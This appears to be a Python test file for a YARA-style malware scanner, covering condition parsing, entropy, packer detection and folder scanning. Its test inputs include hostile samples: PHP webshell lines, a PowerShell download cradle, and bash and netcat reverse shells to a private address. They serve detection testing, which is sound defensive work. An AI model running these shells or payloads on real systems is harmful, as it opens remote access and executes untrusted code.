import os
from pathlib import Path

import pytest

from yuyara import build, entropy, load, match_bytes, scan_path
from yuyara.condition import parse

RULES = load(Path(__file__).resolve().parent.parent / "rules")


def _ids(data: bytes) -> set[str]:
    return {m.rule for m in match_bytes(data, RULES)}


@pytest.mark.parametrize("expr, hit, want", [
    ("$a and $b", {"$a", "$b"}, True),
    ("$a and $b", {"$a"}, False),
    ("$a or not $b", set(), True),
    ("not ($a or $b)", {"$b"}, False),
    ("2 of them", {"$a", "$c"}, True),
    ("all of them", {"$a", "$b"}, False),
    ("any of ($b, $c)", {"$c"}, True),
    ("$a and 1 of ($b*)", {"$a", "$b2"}, True),
])
def test_kosul(expr, hit, want):
    assert parse(expr, ["$a", "$b", "$b2", "$c"])(hit) is want


def test_kosul_hatalari():
    with pytest.raises(ValueError):
        parse("$a and $yok", ["$a"])
    with pytest.raises(ValueError):
        parse("$a $a", ["$a"])


def test_php_webshell():
    assert "php-webshell" in _ids(b"<?php @eval(base64_decode($x)); ?>")
    assert "php-webshell" in _ids(b"<?php system($_GET['c']); ?>")
    assert "php-webshell" not in _ids(b"<?php echo 'merhaba'; ?>")


def test_powershell():
    assert "ps-download-cradle" in _ids(b"IEX (New-Object Net.WebClient).DownloadString('http://x')")
    assert "ps-encoded" in _ids(b"powershell.exe -NoP -enc " + b"SQBFAFgA" * 6)
    assert not _ids(b"Get-ChildItem C:\\ | Sort-Object Length")


def test_reverse_shell():
    assert "reverse-shell" in _ids(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
    assert "reverse-shell" in _ids(b"nc -e /bin/sh 10.0.0.1 4444")


def test_mimikatz_wide():
    data = b"\0" * 64 + "mimikatz".encode("utf-16le") + b"\0" * 8 + "sekurlsa".encode("utf-16le")
    assert "mimikatz" in _ids(data)


def test_pe_entropi_ve_upx():
    assert "pe-high-entropy" in _ids(b"MZ" + os.urandom(8192))
    assert "pe-high-entropy" not in _ids(b"MZ" + b"\0" * 8192)
    assert "upx-packed" in _ids(b"MZ" + b"\0" * 200 + b"UPX0" + b"\0" * 20 + b"UPX1")
    assert "upx-packed" not in _ids(b"xxMZ UPX0")  # MZ ofset 0'da değil


def test_entropi():
    assert entropy(b"") == 0
    assert entropy(b"\0" * 100) == 0
    assert entropy(bytes(range(256))) == 8


def test_klasor_tarama(tmp_path):
    (tmp_path / "a.txt").write_text("merhaba dunya")
    (tmp_path / "b.txt").write_text("baska bir sey")
    rules_dir = tmp_path / "kurallar"
    rules_dir.mkdir()
    (rules_dir / "r.json").write_text('{"id": "t", "strings": {"$d": {"text": "dunya"}}}')
    (tmp_path / "kurallar" / "dunya.txt").write_text("dunya")  # kural klasörü atlanmalı
    rules = load(rules_dir)
    found = [m for kind, m, _ in scan_path(tmp_path, rules, skip={str(rules_dir)}) if kind == "match"]
    assert [Path(m.path).name for m in found] == ["a.txt"]
    assert found[0].strings == {"$d": 8}
    assert len(found[0].sha256) == 64


def test_buyuk_dosya_atlanir(tmp_path):
    (tmp_path / "x.bin").write_bytes(b"dunya" * 100)
    rule = build({"id": "t", "strings": {"$d": {"text": "dunya"}}})
    kinds = [k for k, _, _ in scan_path(tmp_path, [rule], max_size=10)]
    assert kinds == ["skip"]
